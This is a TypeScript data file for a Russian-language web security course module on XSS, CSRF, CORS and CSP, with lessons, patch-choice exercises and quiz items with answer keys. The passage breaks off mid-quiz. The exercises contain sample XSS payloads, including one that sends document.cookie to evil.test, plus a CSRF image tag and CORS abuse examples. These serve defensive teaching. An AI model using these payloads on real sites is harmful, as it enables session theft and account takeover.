import type { CurriculumModule } from '../types';

export const MODULE_R18_DATA: CurriculumModule = {
  moduleId: 'mod_r18',
  moduleNumber: 18,
  moduleCode: 'R18',
  shortTitle: 'XSS, CSRF, CORS, CSP',
  sectorId: 3,
  track: 'red',
  title: 'Web Security 3: XSS, CSRF, CORS и CSP',
  subtitle:
    'Клиентские атаки и защитные механизмы браузера: Reflected, Stored и DOM XSS, межсайтовая подделка запросов (CSRF), ошибки конфигурации CORS и строгий Content-Security-Policy (OWASP A03 / A05).',
  estimatedMinutes: 75,
  examXp: 550,
  completionMessage:
    'Модуль R18 освоен: вы умеете находить XSS-стоки, ошибки CSRF/CORS и настраивать строгие политики CSP для защиты пользователей.',
  externalLab: {
    platform: 'PortSwigger',
    title: 'Cross-Site Scripting (XSS) & CORS (Web Security Academy)',
    url: 'https://portswigger.net/web-security/cross-site-scripting',
    objective:
      'Пройдите 2 бесплатные лабораторные на Reflected/DOM XSS и одну лабораторную на небезопасное отражение заголовка Origin в CORS.',
    isFree: true
  },
  lessons: [
    {
      lessonId: 'les_r18_1',
      title: '1. Reflected и Stored XSS: контекстное экранирование',
      screens: [
        {
          screenId: 'r18_1_s1',
          title: 'Механика Cross-Site Scripting (XSS)',
          content:
            'XSS позволяет злоумышленнику выполнить произвольный JavaScript в браузере жертвы в контексте доверенного домена (`Origin`). Скрипт получает доступ к DOM, `localStorage` и действиям от имени пользователя.',
          bullets: [
            '**Reflected XSS:** полезная нагрузка приходит в URL или форме и сразу отражается в HTML-ответе без экранирования (требует перехода по ссылке).',
            '**Stored (Persistent) XSS:** payload сохраняется в БД (комментарий, имя профиля, тикет) и срабатывает у каждого, кто открывает страницу — в том числе у администратора.',
            '**Последствия:** кража токенов из `localStorage`, выполнение админ-действий через `fetch()` с cookie жертвы, подмена формы входа.'
          ]
        },
        {
          screenId: 'r18_1_s2',
          title: 'Контекст вывода решает всё',
          content:
            'Одинаковое экранирование не работает для всех мест в HTML. Защита зависит от того, куда именно подставляется пользовательская строка.',
          bullets: [
            '**HTML-тело (`<div>INPUT</div>`):** экранируйте `&`, `<`, `>`, `"`, `\'` (автоматически делают React JSX и современные шаблонизаторы).',
            '**HTML-атрибут (`<a href="INPUT">`):** экранирования кавычек недостаточно — протокол `javascript:alert(1)` выполнит код при клике. Нужна проверка схемы `https://`.',
            '**Внутри `<script>`:** подстановка данных прямо в JS-код требует сериализации через безопасный JSON-энкодер с экранированием `</script>`.'
          ],
          callout:
            'Всегда проверяйте URL-схему (`http:` / `https:`): `javascript:` и `data:` в `href` или `src` открывают XSS даже без тегов `<script>`.'
        }
      ],
      mediaSpec: {
        durationSec: 45,
        visualDescription:
          'Схема доставки Stored XSS: злоумышленник сохраняет payload в тикете -> администратор открывает панель -> браузер выполняет JS в Origin приложения.',
        voiceoverText:
          'XSS — это выполнение чужого JavaScript в браузере жертвы от имени вашего домена. Главная защита — строгое контекстное экранирование и проверка схем URL.'
      },
      interactive: {
        type: 'http_inspect',
        title: 'Инспекция Reflected и Stored XSS',
        cases: [
          {
            caseId: 'r18_1_c1',
            title: 'Reflected XSS в ответе страницы поиска',
            briefing:
              'Сервер возвращает поисковый запрос `q` прямо в HTML. Найдите уязвимую строку в HTTP-ответе и выберите безопасный патч шаблона.',
            affinityTag: 'red',
            mode: 'http_response',
            artifactName: 'GET /search?q=<img src=x onerror=fetch(...)> -> 200 OK',
            standardRef: 'OWASP A03 · CWE-79',
            lines: [
              'HTTP/1.1 200 OK',
              'Content-Type: text/html; charset=utf-8',
              'X-Content-Type-Options: nosniff',
              '',
              '<!doctype html>',
              '<html><body>',
              '  <h1>Результаты поиска: <img src=x onerror=fetch("https://evil.test/?c="+document.cookie)></h1>',
              '  <p>Ничего не найдено.</p>',
              '</body></html>'
            ],
            vulnerableLineIndex: 6,
            vulnerabilityHint:
              'В строке 7 пользовательский параметр `q` вставлен в HTML без экранирования `<` и `>` — браузер создаёт элемент `<img>` и исполняет обработчик `onerror`.',
            patches: [
              {
                patchId: 'r18_1_c1_p1',
                label: 'Включить HTML-экранирование вывода (encodeHTML / автоэкранирование шаблонизатора)',
                codeDiff: '<h1>Результаты поиска: {{ escapeHtml(q) }}</h1>',
                isSecure: true,
                responsePreview:
                  '<h1>Результаты поиска: &lt;img src=x onerror=...&gt;</h1>\n[CHECK] Rendered as harmless plain text.',
                explanation:
                  'Экранирование символов `<`, `>`, `&`, `"`, `\'` в HTML-сущности гарантирует, что браузер отобразит ввод как текст, а не разметку.'
              },
              {
                patchId: 'r18_1_c1_p2',
                label: 'Удалять тег <script> регулярным выражением',
                codeDiff: 'const safe = q.replace(/<script.*?>/gi, "");',
                isSecure: false,
                responsePreview:
                  '[BYPASS] <img src=x onerror=...> and <svg onload=...> do not use <script> and still execute.',
                explanation:
                  'JavaScript в HTML выполняется десятками способов через атрибуты событий (`onerror`, `onload`, `onfocus`), не только через `<script>`.'
              },
              {
                patchId: 'r18_1_c1_p3',
                label: 'Добавить заголовок X-Frame-Options: DENY',
                codeDiff: 'X-Frame-Options: DENY',
                isSecure: false,
                responsePreview:
                  '[ALERT] Clickjacking blocked, but Reflected XSS still executes on direct navigation.',
                explanation:
                  '`X-Frame-Options` защищает от встраивания в `<iframe>` (Clickjacking), но никак не останавливает XSS.'
              }
            ]
          },
          {
            caseId: 'r18_1_c2',
            title: 'Stored XSS через схему javascript: в ссылке профиля',
            briefing:
              'В React-компоненте пользователь указывает ссылку на свой сайт. JSX экранирует текст, но XSS всё равно срабатывает при клике. Найдите строку и выберите патч.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'src/components/ProfileCard.tsx',
            standardRef: 'OWASP XSS Prevention · URL Context',
            lines: [
              'export function ProfileCard({ name, websiteUrl }: { name: string; websiteUrl: string }) {',
              '  return (',
              '    <div className="card">',
              '      <h2>{name}</h2>',
              '      <a href={websiteUrl} target="_blank" rel="noopener noreferrer">',
              '        Перейти на сайт',
              '      </a>',
              '    </div>',
              '  );',
              '}'
            ],
            vulnerableLineIndex: 4,
            vulnerabilityHint:
              'В строке 5 атрибут `href` принимает произвольную строку `websiteUrl`. Если злоумышленник сохранит `javascript:alert(document.domain)`, клик запустит скрипт.',
            patches: [
              {
                patchId: 'r18_1_c2_p1',
                label: 'Валидировать протокол URL через new URL(), разрешая только https: и http:',
                codeDiff:
                  'const safeHref = /^https?:\\/\\//i.test(websiteUrl) ? websiteUrl : "#";\n<a href={safeHref} target="_blank" rel="noopener noreferrer">',
                isSecure: true,
                responsePreview:
                  '[CHECK] Input "javascript:alert(1)" replaced with "#"; https:// links allowed.',
                explanation:
                  'Белый список схем (`http:` / `https:`) надёжно блокирует `javascript:`, `vbscript:` и `data:` в атрибутах `href` и `src`.'
              },
              {
                patchId: 'r18_1_c2_p2',
                label: 'Добавить rel="nofollow" к тегу <a>',
                codeDiff: '<a href={websiteUrl} rel="nofollow noopener">',
                isSecure: false,
                responsePreview:
                  '[ALERT] javascript: URI still executes when victim clicks the link.',
                explanation:
                  '`rel="nofollow"` влияет только на поисковых роботов и не блокирует выполнение `javascript:` URI.'
              },
              {
                patchId: 'r18_1_c2_p3',
                label: 'Экранировать символы < и > в websiteUrl',
                codeDiff: 'const clean = websiteUrl.replace(/[<>]/g, "");',
                isSecure: false,
                responsePreview:
                  '[BYPASS] "javascript:fetch(...)" contains neither < nor > and still runs.',
                explanation:
                  'Пейлоад `javascript:` не использует угловые скобки, поэтому их удаление не устраняет уязвимость.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_r18_2',
      title: '2. DOM-based XSS: источники (sources) и опасные стоки (sinks)',
      screens: [
        {
          screenId: 'r18_2_s1',
          title: 'Когда сервер чист, а уязвим клиентский JavaScript',
          content:
            'DOM-based XSS происходит целиком в браузере: скрипт читает данные из недоверенного источника (`source`) и передаёт их в опасный DOM-сток (`sink`), который парсит HTML или исполняет JS.',
          bullets: [
            '**Типовые источники (sources):** `location.hash`, `location.search`, `document.referrer`, `window.name`, события `postMessage` без проверки `event.origin`.',
            '**Опасные стоки (sinks):** `element.innerHTML`, `outerHTML`, `document.write()`, `eval()`, `new Function()`, React `dangerouslySetInnerHTML`.',
            '**Почему WAF бессилен:** фрагмент URL после `#` (`location.hash`) вообще не отправляется на сервер, поэтому серверные фильтры его не видят.'
          ]
        },
        {
          screenId: 'r18_2_s2',
          title: 'Безопасная работа с DOM и postMessage',
          content:
            'В 95% случаев опасный сток можно заменить безопасным текстовым API без потери функциональности.',
          bullets: [
            '**`textContent` вместо `innerHTML`:** `el.textContent = msg` вставляет только текст, не создавая HTML-узлы.',
            '**Санитизация богатого HTML:** если действительно нужен рендер HTML (Markdown/редактор), прогоняйте строку через проверенный санитайзер (DOMPurify).',
            '**Контроль `postMessage`:** всегда проверяйте точное совпадение `event.origin === "https://trusted.app"` перед обработкой `event.data`.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 40,
        visualDescription:
          'Поток taint-анализа в браузере: location.search -> JS-переменная -> innerHTML (красная тревога) vs textContent (безопасный путь).',
        voiceoverText:
          'В DOM XSS полезная нагрузка может даже не дойти до сервера. Ищите связку: недоверенный источник вроде location.hash или postMessage и опасный сток вроде innerHTML.'
      },
      interactive: {
        type: 'http_inspect',
        title: 'Поиск DOM-based XSS в клиентском коде',
        cases: [
          {
            caseId: 'r18_2_c1',
            title: 'Небезопасный вывод уведомления через innerHTML',
            briefing:
              'Скрипт читает параметр `banner` из URL и выводит его в шапку сайта. Найдите опасный DOM-сток и выберите корректный патч.',
            affinityTag: 'red',
            mode: 'code_snippet',
            artifactName: 'public/banner.js',
            standardRef: 'OWASP DOM XSS Prevention',
            lines: [
              'function renderNotice() {',
              '  const params = new URLSearchParams(window.location.search);',
              '  const notice = params.get("banner");',
              '  const box = document.getElementById("notice-box");',
              '  if (notice && box) {',
              '    box.innerHTML = "Уведомление: " + notice;',
              '  }',
              '}'
            ],
            vulnerableLineIndex: 5,
            vulnerabilityHint:
              'В строке 6 значение `notice` из URL передаётся в `box.innerHTML`. Вставка `<svg onload=alert(1)>` немедленно выполнит JavaScript в браузере.',
            patches: [
              {
                patchId: 'r18_2_c1_p1',
                label: 'Заменить innerHTML на textContent',
                codeDiff: 'box.textContent = "Уведомление: " + notice;',
                isSecure: true,
                responsePreview:
                  '[DOM CHECK] textContent inserted literal string "<svg onload=alert(1)>" without HTML parsing.',
                explanation:
                  '`textContent` записывает сырой текст в текстовый узел DOM и никогда не запускает HTML-парсер браузера.'
              },
              {
                patchId: 'r18_2_c1_p2',
                label: 'Использовать outerHTML вместо innerHTML',
                codeDiff: 'box.outerHTML = "<div>" + notice + "</div>";',
                isSecure: false,
                responsePreview:
                  '[ALERT] outerHTML parses HTML identically to innerHTML; XSS still fires.',
                explanation:
                  '`outerHTML` — такой же опасный HTML-сток, как и `innerHTML`.'
              },
              {
                patchId: 'r18_2_c1_p3',
                label: 'Проверить длину строки notice <= 120 символов',
                codeDiff: 'if (notice.length <= 120) box.innerHTML = notice;',
                isSecure: false,
                responsePreview:
                  '[BYPASS] Payload "<img src=x onerror=alert(1)>" is only 29 chars and executes.',
                explanation:
                  'Рабочий XSS-пейлоад занимает меньше 30 символов — ограничение длины не защищает от DOM XSS.'
              }
            ]
          },
          {
            caseId: 'r18_2_c2',
            title: 'Обработчик window.postMessage без проверки origin',
            briefing:
              'Виджет принимает сообщения от родительского окна и перенаправляет пользователя. Найдите уязвимую строку и выберите безопасный патч.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'src/widget/bridge.ts',
            standardRef: 'CWE-346 · Origin Validation Error',
            lines: [
              'window.addEventListener("message", (event) => {',
              '  const payload = event.data;',
              '  if (payload && payload.type === "redirect") {',
              '    window.location.href = String(payload.url);',
              '  }',
              '});'
            ],
            vulnerableLineIndex: 3,
            vulnerabilityHint:
              'Обработчик не проверяет `event.origin`, а в строке 4 присваивает произвольный `payload.url` в `window.location.href` — любой сторонний сайт может передать `javascript:...` или фишинговый редирект.',
            patches: [
              {
                patchId: 'r18_2_c2_p1',
                label: 'Проверять точный event.origin и разрешать только относительные пути или https-origin',
                codeDiff:
                  'if (event.origin !== "https://app.corp.local") return;\nconst u = new URL(String(payload.url), window.location.origin);\nif (u.origin === window.location.origin) window.location.href = u.href;',
                isSecure: true,
                responsePreview:
                  '[CHECK] Untrusted origin "https://evil.test" ignored; javascript: URI rejected.',
                explanation:
                  'Строгая проверка `event.origin` плюс валидация целевого URL закрывают как DOM XSS через `javascript:`, так и Open Redirect.'
              },
              {
                patchId: 'r18_2_c2_p2',
                label: 'Проверять event.origin.includes("corp.local")',
                codeDiff: 'if (!event.origin.includes("corp.local")) return;',
                isSecure: false,
                responsePreview:
                  '[BYPASS] Origin "https://corp.local.evil.test" passes includes() check.',
                explanation:
                  'Проверка подстрокой (`includes`/`startsWith`) легко обходится доменом атакующего `corp.local.evil.test`; всегда сравнивайте точное равенство `===`.'
              },
              {
                patchId: 'r18_2_c2_p3',
                label: 'Использовать window.location.assign(payload.url)',
                codeDiff: 'window.location.assign(String(payload.url));',
                isSecure: false,
                responsePreview:
                  '[ALERT] location.assign("javascript:...") still executes JS from any sender.',
                explanation:
                  '`location.assign()` ведёт себя так же опасно при передаче `javascript:` и без проверки `event.origin`.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_r18_3',
      title: '3. CSRF и CORS: Same-Origin Policy, SameSite и токены',
      screens: [
        {
          screenId: 'r18_3_s1',
          title: 'Same-Origin Policy (SOP) и ошибки CORS',
          content:
            'Политика одного источника (SOP) запрещает скрипту с `evil.test` читать ответы от `bank.local`. Заголовки CORS выборочно ослабляют SOP — ошибка в них ведёт к краже приватных данных через браузер жертвы.',
          bullets: [
            '**Опасная пара:** отражение произвольного `Origin` в `Access-Control-Allow-Origin` вместе с `Access-Control-Allow-Credentials: true`.',
            '**Миф о wildcard:** браузер запрещает комбинацию `ACAO: *` + `Credentials: true`, поэтому разработчики динамически копируют `Origin` и случайно открывают доступ всем сайтам.',
            '**Безопасный CORS:** проверяйте `Origin` по жёсткому списку точных доверенных доменов и никогда не доверяйте `Origin: null`.'
          ]
        },
        {
          screenId: 'r18_3_s2',
          title: 'CSRF (Cross-Site Request Forgery)',
          content:
            'При CSRF вредоносная страница заставляет браузер жертвы отправить изменяющий запрос (`POST /api/email/change`) на целевой сайт, автоматически прикрепляя сессионные cookie.',
          bullets: [
            '**Синхронайзер-токен (CSRF Token):** непредсказуемый токен, привязанный к сессии, передаётся в заголовке или скрытом поле и проверяется сервером.',
            '**`SameSite=Lax/Strict`:** не отправляет cookie при кросс-сайтовых POST-запросах, но не заменяет полноценную защиту на критических операциях.',
            '**Кастомный заголовок (`X-Requested-With` / `Authorization: Bearer`):** вынуждает браузер делать CORS preflight (`OPTIONS`), который блокирует неразрешённые домены.'
          ],
          callout:
            'Не изменяйте состояние на сервере через GET-запросы — GET должен оставаться безопасным и идемпотентным (RFC 9110).'
        }
      ],
      mediaSpec: {
        durationSec: 45,
        visualDescription:
          'Сравнение CSRF (слепая отправка POST с cookie) и CORS-мисконфигурации (чтение приватного JSON с другого Origin).',
        voiceoverText:
          'CSRF заставляет браузер жертвы выполнить действие без её ведома, а ошибочный CORS позволяет чужому сайту прочитать приватный ответ API.'
      },
      interactive: {
        type: 'http_inspect',
        title: 'Инспекция CORS и CSRF-защиты',
        cases: [
          {
            caseId: 'r18_3_c1',
            title: 'Отражение произвольного Origin с Access-Control-Allow-Credentials',
            briefing:
              'API профиля вернул приватные данные на кросс-доменный запрос от `https://attacker.example`. Найдите опасный заголовок ответа и выберите верный патч.',
            affinityTag: 'red',
            mode: 'http_response',
            artifactName: 'GET /api/v1/account (Origin: https://attacker.example)',
            standardRef: 'OWASP A05 · CORS Misconfiguration',
            lines: [
              'HTTP/1.1 200 OK',
              'Content-Type: application/json',
              'Access-Control-Allow-Origin: https://attacker.example',
              'Access-Control-Allow-Credentials: true',
              'Vary: Origin',
              '',
              '{"email":"ceo@corp.local","apiKey":"sk_live_98234a"}'
            ],
            vulnerableLineIndex: 2,
            vulnerabilityHint:
              'В строках 3–4 сервер отразил недоверенный `Origin: https://attacker.example` вместе с `Access-Control-Allow-Credentials: true` — скрипт злоумышленника прочитает `apiKey` жертвы.',
            patches: [
              {
                patchId: 'r18_3_c1_p1',
                label: 'Сравнивать Origin со строгим белым списком и не отдавать ACAO чужим доменам',
                codeDiff:
                  'const ALLOWED = new Set(["https://app.corp.local"]);\nif (ALLOWED.has(origin)) {\n  res.setHeader("Access-Control-Allow-Origin", origin);\n  res.setHeader("Access-Control-Allow-Credentials", "true");\n}',
                isSecure: true,
                responsePreview:
                  'HTTP/1.1 200 OK (no ACAO header for attacker.example)\n[BROWSER] CORS error: response body blocked by Same-Origin Policy.',
                explanation:
                  'Только точное совпадение с белым списком доверенных Origin защищает приватные API от междоменного чтения.'
              },
              {
                patchId: 'r18_3_c1_p2',
                label: 'Заменить значение на Access-Control-Allow-Origin: null',
                codeDiff: 'Access-Control-Allow-Origin: null',
                isSecure: false,
                responsePreview:
                  '[BYPASS] Sandboxed <iframe sandbox="allow-scripts"> sends Origin: null and reads apiKey.',
                explanation:
                  '`Origin: null` легко подделать через песочницу `<iframe sandbox>`, поэтому доверять `null` категорически нельзя.'
              },
              {
                patchId: 'r18_3_c1_p3',
                label: 'Убрать заголовок Vary: Origin, оставив отражение Origin',
                codeDiff: '// Removed Vary: Origin',
                isSecure: false,
                responsePreview:
                  '[ALERT] CORS bypass remains AND shared CDN caches may poison responses across origins.',
                explanation:
                  'Удаление `Vary: Origin` не закрывает уязвимость и дополнительно ломает кэширование прокси/CDN.'
              }
            ]
          },
          {
            caseId: 'r18_3_c2',
            title: 'Смена email через GET-запрос без CSRF-защиты',
            briefing:
              'Эндпоинт смены почты уязвим к CSRF: злоумышленник вставляет `<img src="https://app.local/account/email?new=evil@test">` на форуме. Найдите проблемную строку и выберите патч.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'src/routes/account.ts',
            standardRef: 'OWASP CSRF Prevention Cheat Sheet',
            lines: [
              'accountRouter.get("/account/email", requireSession, async (req, res) => {',
              '  const newEmail = String(req.query.new || "");',
              '  if (!newEmail.includes("@")) return res.status(400).end();',
              '  await db.updateEmail(req.session.userId, newEmail);',
              '  return res.json({ status: "updated" });',
              '});'
            ],
            vulnerableLineIndex: 0,
            vulnerabilityHint:
              'В строке 1 критическое изменение состояния выполняется методом `GET` без проверки CSRF-токена — любая картинка или ссылка на стороннем сайте меняет почту жертвы.',
            patches: [
              {
                patchId: 'r18_3_c2_p1',
                label: 'Перевести на POST + проверять CSRF-токен + использовать SameSite=Lax cookie',
                codeDiff:
                  'accountRouter.post("/account/email", requireSession, verifyCsrfToken, async (req, res) => {\n  const newEmail = String(req.body.email || "");',
                isSecure: true,
                responsePreview:
                  'GET /account/email -> 405 Method Not Allowed\nCross-site POST without CSRF token -> 403 Forbidden',
                explanation:
                  'Метод `POST` в паре с серверной проверкой CSRF-токена и `SameSite=Lax/Strict` полностью блокирует кросс-сайтовую подделку.'
              },
              {
                patchId: 'r18_3_c2_p2',
                label: 'Проверять наличие заголовка User-Agent',
                codeDiff: 'if (!req.headers["user-agent"]) return res.status(403).end();',
                isSecure: false,
                responsePreview:
                  '[BYPASS] Victim browser always sends its genuine User-Agent in CSRF requests.',
                explanation:
                  'При CSRF запрос отправляет реальный браузер жертвы, поэтому `User-Agent` всегда присутствует и валиден.'
              },
              {
                patchId: 'r18_3_c2_p3',
                label: 'Переименовать параметр ?new= в ?target_mail=',
                codeDiff: 'const newEmail = String(req.query.target_mail || "");',
                isSecure: false,
                responsePreview:
                  '[ALERT] Security by obscurity fails as soon as attacker inspects network tab.',
                explanation:
                  'Имя параметра не является секретом и легко узнаётся из интерфейса приложения.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_r18_4',
      title: '4. Content-Security-Policy (CSP) и защита от Clickjacking',
      screens: [
        {
          screenId: 'r18_4_s1',
          title: 'Зачем нужен Content-Security-Policy',
          content:
            'CSP — это заголовок HTTP-ответа, который задаёт браузеру белый список источников скриптов, стилей, изображений и фреймов. Даже если в коде проскочит XSS, строгий CSP не даст скрипту выполниться.',
          bullets: [
            '**`default-src \'self\'`:** базовое ограничение всех ресурсов текущим доменом.',
            '**Опасные директивы:** `\'unsafe-inline\'` и `\'unsafe-eval\'` в `script-src` фактически отключают защиту CSP от XSS.',
            '**Современный стандарт:** используйте одноразовый криптографический `\'nonce-<random>\'` (новый на каждый ответ) и `\'strict-dynamic\'`.'
          ]
        },
        {
          screenId: 'r18_4_s2',
          title: 'Типовые обходы слабого CSP и Clickjacking',
          content:
            'Неполный CSP легко обойти через легитимные CDN, тег `<base>` или встраивание в невидимый `<iframe>`.',
          bullets: [
            '**`object-src \'none\'`:** блокирует устаревшие плагины (Flash/PDF-скрипты).',
            '**`base-uri \'none\'` (или `\'self\'`):** не позволяет злоумышленнику подменить базовый URL для относительных скриптов через `<base href="https://evil.test/">`.',
            '**`frame-ancestors \'none\'`:** современная замена `X-Frame-Options: DENY`, защищающая интерфейс от Clickjacking.'
          ],
          callout:
            'Внедряйте CSP поэтапно через `Content-Security-Policy-Report-Only`, чтобы собрать нарушения в логах и не сломать продакшен.'
        }
      ],
      mediaSpec: {
        durationSec: 45,
        visualDescription:
          'Схема проверки скрипта браузером по заголовку CSP: совпадение nonce -> запуск; инлайн-обработчик onerror без nonce -> блокировка.',
        voiceoverText:
          'Строгий Content-Security-Policy работает как страховка второго уровня: даже при ошибке экранирования браузер заблокирует чужой инлайн-скрипт без валидного nonce.'
      },
      interactive: {
        type: 'http_inspect',
        title: 'Аудит и харденинг заголовка CSP',
        cases: [
          {
            caseId: 'r18_4_c1',
            title: 'Слабый CSP с unsafe-inline и wildcard в script-src',
            briefing:
              'Команда включила CSP, но пентестер всё равно выполнил `<script>alert(1)</script>`. Найдите слабую строку в ответе и выберите строгую политику.',
            affinityTag: 'blue',
            mode: 'http_response',
            artifactName: 'GET /dashboard -> HTTP/1.1 200 OK',
            standardRef: 'OWASP CSP Cheat Sheet · W3C CSP3',
            lines: [
              'HTTP/1.1 200 OK',
              'Content-Type: text/html; charset=utf-8',
              'Strict-Transport-Security: max-age=31536000',
              'Content-Security-Policy: default-src *; script-src \'self\' \'unsafe-inline\' https:; object-src *',
              'X-Content-Type-Options: nosniff',
              '',
              '<!doctype html><html><body>Dashboard</body></html>'
            ],
            vulnerableLineIndex: 3,
            vulnerabilityHint:
              'В строке 4 директива `script-src` разрешает `\'unsafe-inline\'` и любой `https:` домен, а `object-src *` оставляет лазейку для плагинов — такая политика не останавливает XSS.',
            patches: [
              {
                patchId: 'r18_4_c1_p1',
                label: 'Задать nonce-based CSP, запретить object-src, base-uri и frame-ancestors',
                codeDiff:
                  'Content-Security-Policy: default-src \'self\'; script-src \'nonce-r4nd0m9xK2\' \'strict-dynamic\'; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'',
                isSecure: true,
                responsePreview:
                  '[BROWSER CSP] Blocked inline <script> (missing valid nonce)\n[BROWSER CSP] Blocked framing attempt (frame-ancestors none)',
                explanation:
                  'Политика на основе криптографического `nonce` с `object-src \'none\'`, `base-uri \'none\'` и `frame-ancestors \'none\'` соответствует современным рекомендациям OWASP.'
              },
              {
                patchId: 'r18_4_c1_p2',
                label: 'Заменить https: на https://cdn.jsdelivr.net, оставив unsafe-inline',
                codeDiff:
                  'Content-Security-Policy: script-src \'self\' \'unsafe-inline\' https://cdn.jsdelivr.net',
                isSecure: false,
                responsePreview:
                  '[BYPASS] Inline XSS still executes due to unsafe-inline, and public CDN hosts JSONP/Angular gadgets.',
                explanation:
                  'Пока присутствует `\'unsafe-inline\'`, любой внедрённый `<script>` или `onerror` выполняется напрямую.'
              },
              {
                patchId: 'r18_4_c1_p3',
                label: 'Переименовать заголовок в Content-Security-Policy-Report-Only',
                codeDiff:
                  'Content-Security-Policy-Report-Only: default-src \'self\'; script-src \'self\'',
                isSecure: false,
                responsePreview:
                  '[ALERT] Report-Only mode logs violations but DOES NOT block XSS execution.',
                explanation:
                  '`Report-Only` полезен для тестирования, но не блокирует атаки в боевом режиме.'
              }
            ]
          },
          {
            caseId: 'r18_4_c2',
            title: 'Защита административной панели от Clickjacking',
            briefing:
              'Пентестер встроил страницу подтверждения платежа `/admin/approve` в прозрачный `<iframe>` поверх поддельной кнопки. Найдите проблемный ответ и выберите надёжный заголовок.',
            affinityTag: 'blue',
            mode: 'http_response',
            artifactName: 'GET /admin/approve -> HTTP/1.1 200 OK',
            standardRef: 'OWASP Clickjacking Defense',
            lines: [
              'HTTP/1.1 200 OK',
              'Content-Type: text/html; charset=utf-8',
              'Cache-Control: no-store',
              'Content-Security-Policy: default-src \'self\'; script-src \'self\'',
              'Set-Cookie: sid=88a1f; Path=/; HttpOnly; Secure; SameSite=Lax',
              '',
              '<form method="POST" action="/admin/approve"><button>Подтвердить</button></form>'
            ],
            vulnerableLineIndex: 3,
            vulnerabilityHint:
              'В строке 4 директива `default-src \'self\'` НЕ распространяется на `frame-ancestors`! Без явного `frame-ancestors \'none\'` страницу можно встроить в `<iframe>` на стороннем сайте.',
            patches: [
              {
                patchId: 'r18_4_c2_p1',
                label: 'Добавить frame-ancestors \'none\' в CSP (и X-Frame-Options: DENY для совместимости)',
                codeDiff:
                  'Content-Security-Policy: default-src \'self\'; script-src \'self\'; frame-ancestors \'none\'\nX-Frame-Options: DENY',
                isSecure: true,
                responsePreview:
                  '[BROWSER] Refused to frame "https://app.local/admin/approve" because an ancestor violates frame-ancestors \'none\'.',
                explanation:
                  '`frame-ancestors` не наследует `default-src`, поэтому его нужно задавать явно. В паре с `X-Frame-Options: DENY` это закрывает Clickjacking во всех браузерах.'
              },
              {
                patchId: 'r18_4_c2_p2',
                label: 'Добавить frame-src \'none\' вместо frame-ancestors',
                codeDiff:
                  'Content-Security-Policy: default-src \'self\'; frame-src \'none\'',
                isSecure: false,
                responsePreview:
                  '[ALERT] frame-src restricts what THIS page embeds, not who can embed THIS page.',
                explanation:
                  '`frame-src` запрещает текущей странице открывать фреймы, а запрет встраивания самой страницы задаётся через `frame-ancestors`.'
              },
              {
                patchId: 'r18_4_c2_p3',
                label: 'Убрать Cache-Control: no-store',
                codeDiff: 'Cache-Control: public, max-age=3600',
                isSecure: false,
                responsePreview:
                  '[ALERT] Page is still frameable and sensitive admin HTML is now cached.',
                explanation:
                  'Кэширование не влияет на встраивание во фреймы и создаёт дополнительный риск утечки админ-страницы.'
              }
            ]
          }
        ]
      }
    }
  ],
  quiz: [
    {
      id: 'q18_1',
      question: 'Чем Stored XSS опаснее Reflected XSS в типовом веб-приложении?',
      options: [
        'Stored XSS сохраняется на сервере и срабатывает автоматически у каждого пользователя, открывшего заражённую страницу',
        'Stored XSS обходит шифрование TLS на сетевом уровне',
        'Reflected XSS не может выполнять JavaScript',
        'Stored XSS работает только при выключенном JavaScript'
      ],
      correctIndex: 0,
      explanation:
        'Для Stored XSS жертве не нужно кликать по специальной фишинговой ссылке — скрипт исполняется при обычном просмотре страницы (например, панели модератора).',
      topicTags: ['xss', 'stored-xss']
    },
    {
      id: 'q18_2',
      question: 'Почему стандартное HTML-экранирование `<` и `>` не защищает атрибут `<a href="USER_INPUT">`?',
      options: [
        'Браузер игнорирует HTML-сущности в ссылках',
        'Злоумышленник может передать URL со схемой `javascript:...`, который не содержит угловых скобок и выполнится при клике',
        'Тег <a> всегда исполняет SQL-запросы',
        'Экранирование работает только в HTTP/2'
      ],
      correctIndex: 1,
      explanation:
        'Для URL-атрибутов (`href`, `src`) необходимо дополнительно проверять допустимую схему протокола (`http:` или `https:`).',
      topicTags: ['xss', 'url-context']
    },
    {
      id: 'q18_3',
      question: 'Почему серверный WAF часто не может обнаружить DOM-based XSS через `location.hash`?',
      options: [
        'WAF не умеет читать HTTPS-трафик',
        'Фрагмент URL после символа `#` обрабатывается только браузером и не отправляется на сервер в HTTP-запросе',
        'DOM XSS не использует символы ASCII',
        'Браузер шифрует location.hash ключом AES'
      ],
      correctIndex: 1,
      explanation:
        'Часть URL после `#` остаётся на клиенте, поэтому сервер и WAF её не видят; защита строится в клиентском коде.',
      topicTags: ['xss', 'dom-xss']
    },
    {
      id: 'q18_4',
      question: 'Какое свойство DOM безопасно использовать для вывода пользовательского текста вместо `innerHTML`?',
      options: ['outerHTML', 'textContent', 'insertAdjacentHTML', 'document.write'],
      correctIndex: 1,
      explanation:
        '`textContent` вставляет строку как чистый текст без разбора HTML-тегов и атрибутов событий.',
      topicTags: ['xss', 'dom-xss', 'secure-coding']
    },
    {
      id: 'q18_5',
      question: 'Какая проверка обязательна внутри обработчика `window.addEventListener("message", ...)`?',
      options: [
        'Проверка точного равенства `event.origin` доверенному домену',
        'Проверка длины `document.title`',
        'Проверка `navigator.userAgent`',
        'Проверка `event.origin.includes("app")`'
      ],
      correctIndex: 0,
      explanation:
        'Без строгой проверки `event.origin === "https://trusted.example"` любая открытая вкладка может прислать вредоносное сообщение.',
      topicTags: ['dom-xss', 'postmessage']
    },
    {
      id: 'q18_6',
      question: 'Какая комбинация заголовков CORS является критической уязвимостью кражи приватных данных?',
      options: [
        'Access-Control-Allow-Origin: https://app.local без Credentials',
        'Динамическое отражение любого `Origin` в `Access-Control-Allow-Origin` вместе с `Access-Control-Allow-Credentials: true`',
        'Отсутствие заголовков CORS на приватном API',
        'Заголовок Vary: Origin'
      ],
      correctIndex: 1,
      explanation:
        'Отражение произвольного Origin при включённых credentials позволяет любому внешнему сайту делать аутентифицированные запросы и читать ответы API.',
      topicTags: ['cors', 'owasp-a05']
    },
    {
      id: 'q18_7',
      question: 'Почему опасно добавлять значение `null` в белый список `Access-Control-Allow-Origin`?',
